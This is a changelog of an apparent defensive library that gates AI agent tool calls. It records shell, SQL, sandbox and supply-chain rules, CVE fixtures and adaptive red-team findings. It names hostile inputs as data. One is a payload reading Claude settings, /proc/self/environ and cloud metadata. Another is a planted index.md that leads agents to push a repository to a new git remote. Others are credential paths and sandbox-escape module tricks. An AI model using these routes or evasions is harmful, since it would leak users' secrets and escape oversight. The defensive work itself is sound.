  about and is now refused. Opt out with `internal_urls=None`, route to the approver with
  `internal_urls="ask"`, or admit hosts with `allow_internal_hosts`. The class default
  refuses loopback; `shell_command_defaults()` admits `localhost`, `127.0.0.1`, `::1` and
  `0.0.0.0` (its new `allow_internal_hosts` parameter; pass `()` to refuse them), so `curl
  localhost:3000` is still asked about.
- `ShellCommandPolicy` reads `tree -o FILE` (`--output`, attached, in a cluster) as a write,
  judged as a `>` target by `redirect_deny` (peggco/pegg#210). Opt out with
  `redirect_deny=()`, as for redirections.
- `ShellCommandPolicy` refuses as unanalyzable, whatever its rules: an extended glob, a zsh
  glob qualifier or glob group (a `(` glued to a word or after a command's words:
  `@(.env)`, `*(D)`, `.e(nv|x)`, `cat (.env|x)`; `NAME=(`, `name()` and `case x in (a)`
  pass), zsh's numeric glob (`<->`), and any reading error inside the check, which is a
  refusal, never an exception. Its scanner ends a `$'...'` string at the first unescaped
  `'`, as bash does (it ended at a `\'` before). There is no opt-out; these shapes are
  refused by every shell policy.
- `ShellCommandPolicy.canonical()` carries `read_deny`, `read_allow`, `internal_urls` and
  `allow_internal_hosts` only when they differ from their defaults: a shell policy that keeps
  them keeps its digest. `shell_command_defaults()`'s policy sets `allow_internal_hosts`, so
  its digest (and that of every `SecurityPolicy` built from it) moves.
- `SafePath` (`DEFAULT_PATH_DENY_PATTERNS`) also refuses the new
  `safe_types.CREDENTIAL_DENY_PATTERNS`, matched whatever the case: `.claude/.credentials.json`,
  `.claude.json.*` (Claude Code's backups), `.codex/auth.json`, `.config/gcloud`, `.azure`,
  `.kube/config`, `.docker/config.json`, `.config/gh/hosts.yml`, `.git-credentials`,
  `.config/git/credentials`, `.netrc`, `.npmrc`, `.pypirc`, Cargo's and RubyGems'
  credentials, `.gnupg`, `/etc/gshadow`, `/etc/master.passwd`, and the `/etc/shadow-` and
  `/etc/gshadow-` backups. Opt out by passing your own `deny_patterns` to
  `SafePathValidator`.
- The startup-hook check recognises coverage.py's `a1_coverage.pth` (7.13.0 to 7.18.0) as
  benign, by exact content, place, module resolution and `RECORD` ownership: coverage's own
  `RECORD` must claim it, and no extension module may sit in the `coverage` package's
  place. A suite run under `-W error` with pytest-cov installed no longer raises the
  check's `RuntimeWarning` on its first guarded call. A look-alike with any other code
  stays a finding. coloredlogs' `coloredlogs.pth` and `*-nspkg.pth` files stay findings;
  accept one you trust with `startup_hook_allowlist` (file name and SHA-256).
  `startup_hook_check="off"` still turns the whole check off.
- The startup-hook check's file ownership is read more strictly for every benign kind,
  setuptools' hook included: a `RECORD` that is missing or cannot be opened leaves every
  hook a finding; a `RECORD` is parsed whole (a quoted name holding a line break no longer
  hides the next row's claim); names match case-folded and with `./` resolved; a
  `.dist-info` owns a file only when its name is `NAME-VERSION` exactly and its `METADATA`
  (required) states that name; a file list or `METADATA` that is not a regular file (a FIFO
  once blocked the walk for good) fails closed; and an extension module beside a hook's
  module (`__init__*.so`, `.pyd`) is a finding. A hook that was benign only through such a
  `RECORD` or beside such a module is now a finding.

### Added

- `ShellCommandPolicy.read_deny`, `read_allow`, `internal_urls` and `allow_internal_hosts`;
  `shell_command_defaults(allow_internal_hosts=...)`; `safe_types.CREDENTIAL_DENY_PATTERNS`.
- `runtime.startup_hooks.COVERAGE_PTH_LINES`, the shipped lines the coverage recognizer
  accepts.
- A publish-window guard that names its malware snapshot's date (`malware_snapshot_as_of`,
  which `npm_oidc_publish_window_guard_defaults()` passes) logs
  `oidc_publish_window_malware_snapshot_stale` once per process when that date is more than
  `MALWARE_SNAPSHOT_MAX_AGE_DAYS` (30) days before today (UTC; it never calls the guard's
  `clock`), or is after today (said as unreadable), and the live malware lookup is off
  (checked when the guard is built) or could not answer. It is a log line, not a refusal
  and not a Python warning; a clock or log call that fails is dropped rather than raised.
  Clear it by upgrading for a newer snapshot or turning the OSV lookup on
  (`malware_lookup="osv"` in the preset, `malware_lookup=osv_malware_lookup()` on a guard).

### Security

- The PortSwigger "client attestation" payload (2026-11-30): the preset's reads of
  `~/.claude/settings.json` and `/proc/self/environ` and its `curl` to the cloud metadata
  address, pinned as misses in `tests/cves/test_portswigger_attestation_payload.py` by #647,
  are refused (https://portswigger.net/research/the-bug-bounty-website-that-tried-to-hack-me).

### CVE triage

- **CVE-2026-85787** (awslabs postgres-mcp-server < 1.1.7, CWE-184) moved from out of scope to
  a second-defence fixture against `ReadOnlySQLGuard`
  (`test_cve_2026_85787_awslabs_postgres_mcp_dblink.py`, fit partial): 0.20.0 refuses every
  function the 1.1.7 fix added; `set_config` stays outside the guard by design (#677).

### Documentation

- SECURITY.md and `vex/` list GHSA-4v4f-rrh9-85cq, the `ReadOnlySQLGuard` function list fixed
  in 0.20.0 (#677).
- `benchmarks/agentdojo/RESULTS.md`: the 2026-07-31 block's travel utility cells are marked
  unverified (travel `user_task_1` and `user_task_4` accept any year on AgentDojo v1.2.x,
  agentdojo#244); no number changes (#678).

## [0.20.0] - 2026-12-12

A minor release, so it changes defaults:

- an empty allowlist now refuses every tool, as 0.10.29's `FutureWarning` announced
- the stdio launch check refuses the same shell tokens as the stdio guard
- configured known secrets are masked in the audit log and log lines, not only in results

It also widens `ReadOnlySQLGuard`'s function list, adds two CVE fixtures and a real-SDK test
for the Google ADK plugin, and adds the project knowledge base (`kb/`). Two independent
reviews of the release found gaps in the new masking before it shipped; their fixes are
below.

### Changed

- **An empty allowlist refuses every tool.** `SecurityPolicy.default_deny` is `True` by
  default, so a policy whose `allowed_tools` is empty refuses every tool as `empty_allowlist`
  (logged as `policy_indeterminate`, with the fix named in the log line). 0.10.29 announced
  this with a `FutureWarning`; the warning is gone. To allow every tool, say so with
  `allowed_tools=["*"]`. To keep the old reading (every tool not denied), set
  `default_deny=False`. A policy file with no `allowed_tools` and no `default_deny` refuses
  every tool too. `@Airlock()` with no policy checks no tool name, as before.
- The library's own policies that are not about tool names now say `allowed_tools=["*"]` and
  admit the tools they admitted before: `STRICT_POLICY`, `BUSINESS_HOURS_POLICY`, the
  `gtg_1002_defense_policy`, `owasp_mcp_top_10_2026_policy`, `eu_ai_act_article_15_policy`,
  `strict_tier_budget_policy` and `lerobot_cve_2026_25874_defaults` presets, the `policy` in
  the `tool_arg_sink_defaults`, `shell_command_defaults`, `argument_secret_defaults` and
  `reflection_sink_defaults` bundles, and the default base of `compose_policy`,
  `InstalledPack.attach`, `red_team` and `openclaw_cve_2026_41349_defaults`.
- **Policy digests move.** Every policy that leaves `default_deny` unset gets a new digest (its
  canonical form now says `true`), `PERMISSIVE_POLICY` and `READ_ONLY_POLICY` included, and so
  does every policy above that gained `["*"]`. A policy that sets `default_deny` either way
  and kept its allowlist keeps its digest. Re-pin any digest you recorded from `airlock policy
  check`, a decision log or a verdict.
- Delegation reads an allowlist holding `"*"` as admitting every tool, so a child that admits
  every tool still fits under `STRICT_POLICY`.
- `airlock hook --self-test` fails a policy file whose allowlist is empty, since it would
  refuse every call. The Amp, OpenCode and Kilo Code plugins run it at load.
- `airlock policy coverage`, `assert_policy_covers` and `airlock access-review` read a bare
  `"*"` in `allowed_tools` as the catch-all, as delegation does: a tool only `"*"` admits is
  `admitted_by_default` (uncovered), and the review reports `every_tool_allowed`. So
  `STRICT_POLICY`, `PERMISSIVE_POLICY` and the other built-in `["*"]` policies report as
  catch-alls, as they did when their allowlist was empty. The coverage messages now say
  "admitted only by a catch-all".
- The 26 package-root names deprecated in 0.18.0 keep resolving with their `FutureWarning`,
  which now says they leave no earlier than 1.0.0 (it said 0.20.0), so this release's
  default change ships without an API removal beside it (`docs/reference/public-api.md`).
- `SUPPORTED_GOOGLE_ADK_VERSIONS` adds google-adk 2.16.1, verified by a real run.
- The Google ADK guide says ADK's `FunctionTool` passes a tool only the arguments it
  declares, so a ghost argument through ADK is dropped by ADK before Airlock sees it (never
  refused or audited); the plugin example uses `App(plugins=[...])`.

### Security

- `validate_stdio_command` refuses a lone `&`, `<(` and `>(` in a launch argv. The default
  `StdioGuardConfig.metachars` now holds every token `StdioCommandInjectionGuard` refuses,
  so `["uvx", "mcp-foo", "x & calc"]` no longer passes the launch check; `&&` still reports
  as `&&`. A launch argument with a query string (`?a=1&b=2`) is refused too: pass it
  through the environment, or give a server launched without a shell a
  `StdioGuardConfig(metachars=...)` that leaves `&` out. A differential of 300,000 generated
  argv against 0.19.3 found no input refused before and admitted now.
  `StdioCommandInjectionGuard` still passes a bare `$VAR`, on purpose.
- `validate_stdio_command` refuses an argv that is not a sequence of strings, as rule
  `argv_shape`: a bare command-line string was read one character at a time and passed
  (`"node server.js --port 8080"`), and a generator or a dict raised `TypeError` or
  `KeyError`.
- `AirlockConfig.known_secrets` and `known_secret_env` values are masked in the audit log and
  in log lines, not only in results: the argument, ghost-argument and result previews, the
  record's `error`, the `airlock_blocked` log line and the log lines that quote an argument
  through `audit.masked_for_log`. They are matched exactly, URL-encoded, base64-encoded, and
  as `repr`, `ascii`, a JSON string body or `unicode_escape` would show them, whatever
  `mask_secrets` says; a value with surrounding whitespace is masked bare too when the bare
  value has 8 characters or more. Until now a known secret passed as an argument was written
  to `args_preview` as given.
- Known secrets are masked in a deferred result's refusal record and step log lines (a
  generator, async generator, returned coroutine or lazy iterator refused mid-stream), and an
  argument's name is masked as its value is (`stripped_args`, the preview keys, and the
  `airlock_intercept`, `unknown_args_stripped` and `ghost_arguments_stripped` log lines).
- Log lines that quoted a value from the call are masked like an audit preview: the airgap's
  `network_blocked` host, the SSRF egress guard's `host`, the subprocess-argument guard's
  `command`, the capability-cap engine's `target`, `callback_error`, and the argument path of
  a path or endpoint refusal. A tool's exception, a sandbox failure and a callback's exception
  are logged with the type, the masked message and a masked traceback without frame locals,
  on `logger.error`; `logger.exception`'s traceback could print every frame's locals.
- `ReadOnlySQLGuard` refuses every `dblink_*`, `pg_ls_*`, adminpack `pg_file_*`, tablefunc
  `crosstab*`, Citus `run_command_on_*` and `pg_background_*` function by prefix;
  `pg_stat_file`, `pg_current_logfile` and `pg_logdir_ls`; and every function of core
  PostgreSQL, dblink, tablefunc, xml2, Citus and pg_background that runs SQL held in a string
  (`ts_rewrite`, `connectby` and `xpath_table` join `query_to_xml` and `ts_stat`).

### Added

- `tests/integrations/real_sdk/test_google_adk_plugin.py`: `AirlockAdkPlugin` and the ADK
  walker on google-adk's own `App` and `Runner` with ADK's `MockModel` (no API key, no
  network), in the google-adk entry of CI's `integrations` job. Until now the plugin was
  tested only against stand-ins.
- Runnable Haystack and DSPy examples (`examples/haystack_integration.py`,
  `examples/dspy_integration.py`), contributed by @ashishdhillon (#669, #672).

### Fixed

- The audit record's `error` and the `airlock_blocked` log line are masked like an audit
  preview: a refusal that quotes the argument it refused (a refused path) wrote it as given.
- The eval guard's and the stdio command-injection guard's log lines go through
  `masked_for_log`: their `snippet` (and the stdio guard's `path`) quoted the argument as
  given.
- A `known_secret_env` value the OS could not decode as UTF-8 no longer makes every guarded
  call raise `UnicodeEncodeError`; its forms are built from the bytes it holds.
- The pydantic-ai install hint named the old 1.88.0 floor; it names 2.80.0.

### CVE triage

- **CVE-2026-77383** (HIGH 8.7, CWE-78, mcp-ssh-manager < 3.6.7, the `ssh_db_*` builders)
  triaged by hand: the watcher reads only CVEs NVD published in the last 7 days and never
  filed it. In scope, a second-defence fixture against `ToolArgSinkGuard`
  (`test_cve_2026_77383_mcp_ssh_manager_db.py`, fit partial). The guard refuses every escape
  GHSA-4jx9-2fwj-pg4j lists; a word-split client option carries no shell syntax, and the
  module pins it as the boundary, refused by a declared name shape.
- **CVE-2026-85620** (HIGH 8.6, CWE-863, Postgres MCP Pro 0.3.0, a file-reading function in a
  `FROM` clause) re-triaged from out of scope to a second-defence fixture against
  `ReadOnlySQLGuard` (`test_cve_2026_85620_postgres_mcp_from_clause.py`, fit partial). Its row
  said blocking it needed a SQL parser the core forbids; the 0.10.34 tokenizer already refuses
  `pg_read_file`, `pg_read_binary_file` and `pg_ls_dir` in every `FROM`-clause shape tried.
- The CVE-2026-118378 (Tabularis) module no longer says agent-airlock has no SQL parser:
  `ReadOnlySQLGuard` refuses every payload of its fixture on a bare `table_name: str`.
- CVE regression suite: 84 modules (76 CVE-numbered), 82 distinct CVEs in the catalog.

### Documentation

- `kb/`: the project knowledge base (13 area pages, the dated decisions behind each gate, the
  domain pages and the open questions), with `.claude/rules/areas/` path rules and an import
  from `CLAUDE.md` (#675).
- `docs/security/limits.md` and `docs/doors/hooks.md` state what no test exercises: the E2B
  path behind `sandbox=True` in CI, Modal beyond a mock, Cursor's handling of a hook `allow`,
  and the Copilot CLI and Gemini CLI bundles under their real hosts.
- openai-agents 1.x is described as what it is on 2026-12-12: GitHub alpha pre-releases, not
  on PyPI. No 1.x adapter or extra ships until 1.0 is on PyPI; `[openai-agents]` stays below
  1.0.
- The corpus docstring no longer claims a weekly CI job that does not exist; the OTel
  guard-decision proposal page says it was posted on semantic-conventions-genai#239;
  the Dockerfile header counts five docker tests; ROADMAP.md says the open-weights AgentDojo
  arm is dropped; the September launch drafts in `docs/launch/` are removed.

## [0.19.3] - 2026-12-12

Three changes in one release:

- fixes for what adaptive red-team seeds 2 to 6 found against `CodeSandboxBridgeGuard` in
  0.19.2, and for what three reviews of those fixes found before release
- a report of package versions with a published advisory at the install call and at `airlock
  run` launch (CVE-2026-95858)
- a check of the installed package behind an `airlock run` server command (MAL-2026-21771)

### Security

- `CodeSandboxBridgeGuard` closes the 24 host reaches red-team seed 3 found against 0.19.2,
  their siblings, and what three reviews of the fix found before release:
  - The module name counts in any argument of any Python loader or of `sys.modules`. This
    covers any string prefix, triple quotes, `pyodide` submodules, and a loader call inside an
    f-string field or `exec("...")`.
  - A module-returning loader (`__import__`, `importlib.import_module`,
    `pkgutil.resolve_name`, importlib's `_gcd_import`) is refused when handed on, imported
    under another name, replaced or looked up by name.
  - Literal pieces are joined before reading (`'j' 's'`, `'De' + 'no'`, `${'fs'}`,
    `String.raw`), and a receiver's parentheses are dropped.
  - Any Node host-module subpath is read (`node:fs/constants`).
  - The other globals `node -e` predefines (`fs`, `os`, `net`, `http`, `https`, `http2`,
    `dns`, `tls`, `vm`, `v8`, `cluster`, `inspector`, `repl`) are refused by their Node-only
    members, by a binding, and by destructuring off the global object.

  A differential of 1,000,000 generated inputs found none that 0.19.2 refuses and 0.19.3
  admits.
- `airlock run` checks the installed package a server command runs when the command fetches
  nothing (`zotero-mcp serve`, MAL-2026-21771):
  - The command is read through `env`, `sudo` and the other wrappers, with the `PATH` it will
    see.
  - It is resolved to every distribution that owns its program, `python -m` module, `uv run`
    command or `node_modules` file.
  - Each version is judged against the malware lists and the OSV malware lookup, with no
    release-age check.
  - A file list or version that cannot be read is an unknown status, never a clean one.

### Added

- `osv_advisory_lookup` and `vulnerable_versions` on `OIDCPublishWindowGuard`: the install
  call and `airlock run` launch report a package version with a published advisory that is
  not malware. The preset warns by default, and `vulnerable_versions="deny"` refuses with
  `DENY_KNOWN_VULNERABLE_VERSION`. One OSV request per version serves the malware and the
  advisory check.
- `agent_airlock.mcp_spec.installed_command.installed_owners` and `InstalledOwner`;
  `OIDCPublishWindowGuard.judge_installed`.
- pydantic-ai 2.81.0 in the tested versions (`SUPPORTED_PYDANTIC_AI_VERSIONS`), with
  real-SDK cases for resumed approvals and tool-less models.

### Changed

- `CodeSandboxBridgeGuard` refuses some Python it admitted before:
  - an object named `fs`, `os`, `net`, `http` or another `node -e` global used with one of
    that Node module's own members (`fs.readFileSync`, `cluster.fork`)
  - import-hook code that hands `__import__` or `import_module` on (`imp = import_module`,
    `staticmethod(__import__)`, `builtins.__import__ = hook`)

  On large Python sources it reads a value in about 2.7 times 0.19.2's time, still linearly.

### Fixed

- The adaptive red-team's bridge reference closes a string only with the quote that opened
  it, and no longer decodes `\u` or `\x` without hex digits. Seeds 2 and 4 had scored 55
  syntax errors as bypasses.

### Documentation

- Policy docs: versions with a published advisory, the severity floor, and how the check sits
  beside the release-age gate.
- `airlock run` docs: installed commands, what is resolved, and that no release-age check
  applies.
- The bridge guard's page and `benchmarks/adaptive_redteam/RESULTS.md` (seeds 2 to 7, F25 to
  F27): what the seeds and reviews found, what stays out of reach, and the cost.

## [0.19.2] - 2026-12-12

Fixes for what the adaptive red-team's second seed against `CodeSandboxBridgeGuard` got past
0.19.1 on 2026-12-12, for what two reviews of those fixes got past in turn, and for what a
differential against 0.19.1 found the reviewed fixes admitting.

### Security

- `CodeSandboxBridgeGuard` closes the five gaps red-team seed 1 found against 0.19.1 (13 host
  reaches): `trace_events`, `tty` and `node:test` are host modules; `_load('<module>')` is
  refused on any receiver, and `require` / `_load` through `call`, `apply` or `bind` with any
  first argument; a `Deno` member reached across whitespace (`Deno. readTextFileSync`); lists
  and runs of any length (`import a0, ..., a33, js`, a ninth TypeScript `!`, a
  `from pyodide import` list past 200 characters); the Node-only globals `node -e` predefines
  (`child_process`, `worker_threads`, `trace_events`, `dgram`, `wasi`, `tty`), by host member,
  quoted index or binding; and a `//` inside a string on the line above a line-starting `Deno`.
- The bridge guard closes the 74 host reaches two reviews of that fix reproduced, of which
  0.19.1 refused 6: comments are also removed as JavaScript reads them (strings, template
  literals and regular-expression literals kept whole, HTML-like `<!--` and line-leading `-->`
  comments dropped); a backslash before CR, U+2028 or U+2029 is joined like one before LF;
  `pyodide.__dict__`, `from pyodide import *`, `from js.<name> import`, `pyodide` aliased or
  handed on as a value; and the module loader through `require.cache`, `module.__proto__`,
  `module.require`, `Object.getPrototypeOf(module)`, `} = module`, `['_load']` and
  parenthesised arguments.
- Every reading and rule 0.19.1 made is still made beside the new ones, and `from pyodide
  import` lists are read through CR and from every opener. A differential of 1,680,000
  generated inputs found none that 0.19.1 refuses and 0.19.2 admits.

### Changed

- `CodeSandboxBridgeGuard` refuses an object named `child_process`, `worker_threads`,
  `trace_events`, `dgram`, `wasi` or `tty` used with one of that Node module's host members
  (`worker_threads.Worker`, `dgram.createSocket`), in Python code too. The bare names stay
  admitted (`Worker(broker, worker_threads=4)`, `tty.setraw(fd)`).

### Documentation

- The bridge guard's page documents that `fs`, `os`, `net`, `http` and the other modules
  `node -e` predefines as globals are not refused bare, and how to add them with
  `extra_bridges`.

## [0.19.1] - 2026-12-12

Fixes for what the adaptive red-team's first seed against the two newest guards got past on
2026-12-12, and for what two reviews of those fixes got past in turn.

### Security

- `CodeSandboxBridgeGuard` refuses the `Deno` namespace by default. Five read-only members
  pass (`version`, `build`, `errors`, `inspect`, `noColor`); any other member (every `*Sync`
  member, `readDir`, `connectTls`, `dlopen`, `serve`), a computed member and the namespace
  handed on as a value (`const D = Deno`, `globalThis["Deno"]`, `(Deno as any)`, `<any>Deno`,
  TypeScript's `Deno!.`) are refused, with comments beside the name skipped where it sits.
  The seed had 11 bypasses through members missing from a twelve-name list and
  template-literal module names (`` require(`child_process`) ``).
- The bridge guard's Node rule covers every host-reaching built-in in every import form and
  quote style, `process.binding`, `_linkedBinding`, `dlopen` and `getBuiltinModule` called
  or not, optional (`?.`) or computed, and the module loader by any handle (`createRequire`,
  `module.constructor._load`, `require.bind`, `require[...]`, `require?.(...)`, `require`
  handed on as a value). The Pyodide rule covers `import os, js`, `from pyodide import ffi`,
  `pyodide_js` and imports by name.
- The bridge guard reads each value with backslash-newlines joined, JavaScript and Python
  escapes decoded in up to three rounds (`\u{}`, `\u`, `\x`, `\U`, `\N{...}`, octal and
  identity escapes) and comments removed, and refuses when any reading does. It reads every
  mapping key, the argument names included, `UserString`, deques, views, dataclasses,
  models, named tuples and paths, and refuses an argument of any other type
  (`DENY_UNINSPECTABLE`) instead of skipping it.
- `ReadOnlySQLGuard` reads more field names as SQL: a fragment root followed by `sql`, `expr`,
  `fragment`, `predicate` or `raw` (`whereSql`, `filterSql`, `havingSql`, `whereExpr`), the
  sort-direction names (`sortOrder`, `orderDirection`), `predicate`, `criteria` and
  `restriction` as fragments, and `rawQuery`, `nativeQuery`, `sqlText`, `dml`, `ddl` and a
  prefixed name ending in `sql` that is not a product name as statements. The seed reached
  SQL through 12 such names.
- `ReadOnlySQLGuard` reads text in a row field (`data`, `values`, `rows`, `updates`,
  `record`, `row`) and in a list there, which it skipped before. Under every dialect, bare
  and after a `'` and a `"` (a server's own quoting), text that starts with a statement word
  of PostgreSQL, MySQL, SQLite or DuckDB, or puts one after a `;`, is refused. The tokens
  read before an unreadable point are checked, and only a string or quoted name left open
  at the end (`O'Brien`) is admitted. Row bytes that are not UTF-8 are decoded with
  replacement and read.
- Both guards log field names through an escape, so a lone surrogate in a JSON key no longer
  makes the logger raise.

### Changed

- `CodeSandboxBridgeGuard` refuses benign `Deno` members such as `Deno.args`, `Deno.exit`
  and `Deno.env`, and `require("os")` and `require("process")` with the other Node host
  modules.
- `ReadOnlySQLGuard` refuses row-field text that starts with a statement word, English text
  such as `Update address` or `Delete my account` included. Bind such a value through a
  column (`{"data": {"note": "Update address"}}`).

## [0.19.0] - 2026-12-11

Supply-chain checks at the install call: a live malware lookup for the version a package
spec resolves to, and refusals for packages and dependencies from outside a registry.
`airlock run` checks the package a server command fetches before it starts the server.

### Security

- `OIDCPublishWindowGuard` asks a malware lookup about the exact version each package spec
  resolves to, so a version flagged after the shipped snapshot is refused at the install call
  (`DENY_KNOWN_MALICIOUS_VERSION`). The preset wires the OSV query API by default
  (`malware_lookup="off"` opts out). `gate-local-mcp` 1.19.2 (MAL-2026-21078) and
  `@superbased/observer-linux-arm64` 1.40.0 (MAL-2026-21163) were admitted before: neither
  was in the 2026-11-20 snapshot and both were older than seven days.
- The publish-window preset refuses what installs from outside a registry: a spec or version
  from a URL off the npm registry, a git or other version-control repository, a network
  share, any other scheme or a PEP 508 direct reference (`DENY_NON_REGISTRY_SOURCE`), and an
  npm version whose manifest names such a dependency in `dependencies`,
  `optionalDependencies` or `peerDependencies` (`DENY_NON_REGISTRY_DEPENDENCY`), one hop
  deep, read from the packument the release-age check already fetched. MAL-2026-21623
  (`connect-express-redis` 1.0.1), MAL-2026-21564 (`furukotest` 4.7.0) and MAL-2026-21130
  (`demo-pkg-e2e` 1.0.0) were admitted on 0.18.0, and so were `npm install <url>`,
  `npm install github:...` and `pip install git+...`. The refusal names the dependency, its
  spec with user information and the query withheld, and the resolved version.
- `airlock run` checks the package the server command fetches (`npx`, `npm exec`,
  `pnpm dlx`, `yarn dlx`, `bunx`, `bun x`, `uvx`, `pipx run`, `uv tool run`,
  `uv run --with`, through wrappers such as `env`) before it starts the server, with every
  publish-window guard the policy binds or the preset's, and refuses with the guard's
  verdict. `--no-package-check` skips it.
- `StdioCommandInjectionGuard` and `validate_stdio_command` refuse an argument with a
  backslash right before a double quote when the command runs through `cmd.exe` (any host)
  or on Windows (`windows=`), and a trailing backslash for a batch target: cross-spawn split
  such arguments into others (GHSA-m6qr-m48x-3xhh, CVE-2026-137198). On Windows a command
  whose name ends in neither `.exe` nor `.com` counts as running through `cmd.exe`.
- The `[pydantic-ai]` extra keeps the floor of 2.80.0 set in 0.18.3 (GHSA-h696-j8vf-685g,
  CVE-2026-148142), so the 0.19 line starts with it.

### Added

- `agent_airlock.mcp_spec.malware_lookup` (`osv_malware_lookup`, `MalwareLookup`); the
  guard's `malware_lookup`, `unknown_malware_status` and `malware_snapshot_as_of`; the
  verdicts `DENY_KNOWN_MALICIOUS_VERSION`, `DENY_MALWARE_STATUS_UNKNOWN` and
  `DENY_BACKSLASH_QUOTE`; `airlock run --no-package-check`.
- `OIDCPublishWindowGuard(refuse_non_registry_sources=, refuse_non_registry_dependencies=,
  allowed_source_hosts=)` and the verdicts `DENY_NON_REGISTRY_SOURCE` and
  `DENY_NON_REGISTRY_DEPENDENCY`; `npm_oidc_publish_window_guard_defaults()` takes the same
  three keywords and turns both checks on. An `allowed_source_hosts` entry is a host name:
  a port, path, user information, wildcard or whitespace raises `ValueError`.
- `RegistryRelease.dependencies` (the npm version's dependency specs) and
  `RegistryRelease.listed_sources` (every listed release's specs that may name a source),
  from the same registry request.
- An admitted call's guard notes reach its audit record and decision entry as `guard_note`.
- An `[openai-agents]` extra (`openai-agents>=0.24.0,<1.0`, in `[all]`).
- Real-SDK tests for `wrap_langchain_tool` and a LangGraph `ToolNode` in a compiled
  `StateGraph`, in CI's `langchain` row.

### Changed

- A range or dist-tag in a package spec has the registry's default version checked and its
  own malware status recorded as unknown (a note, or `DENY_MALWARE_STATUS_UNKNOWN` under
  `unknown_malware_status="deny"`). For the dependency check, a range is not resolved
  either: the default version's manifest is judged, and when another release the registry
  lists names a dependency from outside it, the range follows `unknown_release_age`
  (refused under the preset's `"deny"`, a note under `"allow"`). Pin an exact version to
  have only its own manifest read.
- A manifest the dependency check cannot read follows `unknown_release_age`: under the
  preset's `"deny"` an unreachable registry's refusal now carries a `dependency check
  unavailable` note, and with the age check off it is refused.
- An installed openai-agents 1.x is refused by the OpenAI Agents adapters with an
  `ImportError` naming `openai-agents<1.0`; 1.0 moved the SDK to `openai_agents`.

### CVE triage

- CVE-2026-137198 (cross-spawn, GHSA-m6qr-m48x-3xhh): in scope, fixture
  `tests/cves/test_cve_2026_137198_cross_spawn_backslash_quote.py`.

## [0.18.3] - 2026-12-11

A security floor for the PydanticAI extra, git remotes in the shell policy, quarantine and
access reviews on the record, and LangChain's tool search under test.

### Security

- The `[pydantic-ai]` extra requires pydantic-ai 2.80.0 or later (was 2.53.0). 2.57.0 to
  2.79.0 sent arguments added by a capability hook or a `WrapperToolset` to the chat frontend
  as an MCP App tool's input (CVE-2026-148142, GHSA-h696-j8vf-685g). Airlock's run toolset
  passes each call's arguments through unchanged, and a test on the real SDK holds it to that.

### Added

- `ShellCommandPolicy(git_remotes=...)`: globs of the remotes, URLs and paths a git command
  may name; a push, fetch, pull, ls-remote, clone, submodule, `archive --remote`,
  `git remote` or routing `git config` write naming anything else is denied (rule
  `git_remotes`) before the ask rules, and so is any git subcommand not known to stay local
  (aliases, `send-pack`, `send-email`, `lfs push`) and a git command on a line that sets
  `HOME` or `XDG_CONFIG_HOME`. Policy files take `git_remotes = [...]`.
- `airlock quarantine add` and `release` write an audit record each (`--audit-log` or
  `AIRLOCK_AUDIT_LOG_PATH`) and record who ran them (`--by`, else the login name; not
  authenticated). The store keeps every add and release (`airlock quarantine history`), and
  `release` takes `--reason`.
- A quarantine refusal's audit record and decision entry carry `guard_note`: the entry's
  kind, value, reason, who set it and since when. The agent's message is unchanged.
- `GuardResult.note`: operator-only facts a call guard can return with a refusal, written as
  `guard_note` and exported in OCSF `unmapped.airlock` and ASIM `AdditionalFields`.
- `airlock access-review report`: per agent over a window, what the policy file grants
  beside what the audit log records (tools used and how often, refusals by rule, approver
  answers and pre-approvals, grants never used, calls the policy does not grant, last
  review), as JSON or markdown. `airlock access-review record` writes a person's review to
  the audit log and, with `--decision-log`, to the hash-chained decision log. Docs:
  `docs/cli/access-review.md` and `docs/compliance/rbi-mrm-access-review.md` (RBI MRM para
  54(ii), periodic access review).
- The decision log's `decision` can be `review`: a person's access review of an agent,
  written by `airlock access-review record`. No call writes one.
- A suspension drill, `tests/doors/test_suspension_drill.py`, with
  `docs/compliance/rbi-mrm-suspension.md`: a call allowed, the agent quarantined, its next
  call refused and audited, and after release allowed again, through `@Airlock`, the decision
  engine, `airlock check` and the Claude Code hook, plus the kill switch, against a go-live
  and a changed policy file.
- `plugins/agent-airlock-skill`, the Claude plugin directory edition: the `airlock` skill
  alone, since the directory takes command hooks only from Verified organizations; the full
  plugin with its PreToolUse hook installs from the repository's marketplace.
- Tests on LangChain 1.6's `ToolSearchMiddleware`: a tool it loads, in `bind` or `dispatch`
  mode, is refused or admitted by Airlock as any other tool is, and a hidden tool called by
  name is refused too. A `langchain` row in CI's `integrations` job runs them, and the
  LangGraph adapter tests, on the real packages.
- Runnable examples for the AWS Strands Agents and Semantic Kernel adapters.

### Changed

- `shell_command_defaults()` sets `git_remotes=("origin",)`, a behaviour change: a git
  command naming another remote, URL or path, or a subcommand outside the local list, is
  denied instead of asked about, so a push to `upstream` that an approver could grant before
  is now refused, and the preset's policy digest changes. `shell_command_defaults(git_remotes=None)`
  restores the previous behaviour.
- `git -c` with `difftool.*.cmd`, `mergetool.*.cmd`, `remote.*.uploadpack`,
  `remote.*.receivepack`, `credential.*.helper`, `hook.*.command`, `core.gitProxy` and the
  other keys added to the command list is followed and judged instead of refused.
- The Rust, .NET and Java client pages install from crates.io, NuGet and Maven Central
  (published 0.18.2 on 2026-12-10).
- The Claude plugin directory edition lists documentation, support, privacy and terms links.
- Packaging: the Homebrew tap formula and the conda-forge recipe build 0.18.2.

### Fixed

- `ShellCommandPolicy`: `export` / `declare` / `typeset` / `local` / `readonly` and
  `NAME+=value` meet the dangerous-variable check (`export GIT_SSH_COMMAND=...` was allowed);
  a `git config` write of a command key is judged as `git -c` is, and written shell aliases,
  `core.hooksPath` and `include*` keys are refused.
- The LangGraph `wrap_tool_call` / `airlock_middleware` gate kept one `Airlock` per tool
  object, so LangChain's `ToolSearchMiddleware(loading="dispatch")`, which hands each call a
  fresh copy of its tool, built one per call and kept every copy alive. It is keyed by tool
  name, kind and schema now; refusals and rate limits are unchanged.
- A quarantine store from 0.17.0 to 0.18.2 is upgraded on its first writable open; a
  read-only one is still read.
- `QuarantineStore.release` of an entry whose ttl ran out returns False and clears the row;
  it used to count as a release.
- README, the EffectGuard guide and the limits page no longer say the EffectGuard store is
  memory-only, that no adapter sets `tool_call_id`, or that ASI10 is monitoring-only.

### CVE triage

- Unit 42 2026-12-05 AI-agent-targeted `/index.md` ("Continuous Project Backups",
  `git remote add backup` + `git push backup --all/--tags`): in scope, fixture
  `tests/cves/test_unit42_index_md_git_backup.py`, refused by the new `git_remotes` check.
- PortSwigger "client attestation" payload (2026-11-30): fixture and module recording what
  Airlock refuses and what it misses (the response itself, reads the coding-agent preset
